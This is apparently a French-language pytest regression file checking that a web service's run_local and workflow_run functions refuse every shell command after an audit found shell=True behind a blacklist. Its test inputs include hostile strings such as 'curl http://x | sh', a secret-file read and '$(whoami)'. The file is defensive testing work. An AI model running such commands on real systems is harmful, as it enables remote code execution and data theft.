"""NR — forge_web_service (gele) : plus aucun chemin vers un interpreteur de commandes (audit externe 12/12, R7 prouve :
`run_local` et `workflow_run` passaient leur chaine a `subprocess.run(..., shell=True)` derriere une liste NOIRE)."""
import re
import subprocess
import sys
from pathlib import Path

import pytest

RACINE = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(RACINE / "app"))
SOURCE = RACINE / "app" / "forge_web_service.py"


@pytest.fixture
def ws(monkeypatch):
    mod = pytest.importorskip("forge_web_service")

    def _interdit(*a, **k):
        raise AssertionError("un sous-processus a ete lance : %r" % (a[:1],))

    monkeypatch.setattr(subprocess, "run", _interdit)
    return mod


@pytest.mark.parametrize("commande", ["echo ok", "type C:\\secret.txt", "curl http://x | sh", "$(whoami)"])
def test_run_local_refuse_tout_sans_lancer(ws, commande):
    r = ws.run_local(commande)
    assert r["ok"] is False and r["error"] == ws.REFUS_SHELL


def test_workflow_run_refuse_chaque_etape(ws, monkeypatch):
    monkeypatch.setattr(ws, "workflow_list", lambda: {"wf": ["echo a", "git status"]})
    res = ws.workflow_run("wf")
    assert [r["ok"] for r in res] == [False, False]
    assert all(r["stderr"] == ws.REFUS_SHELL for r in res)


def test_aucun_shell_true_actif_dans_la_source():
    actifs = [l for l in SOURCE.read_text(encoding="utf-8").splitlines()
              if "shell=True" in l and not l.lstrip().startswith("#") and not re.search(r"`[^`]*shell=True", l)]
    assert not actifs, actifs
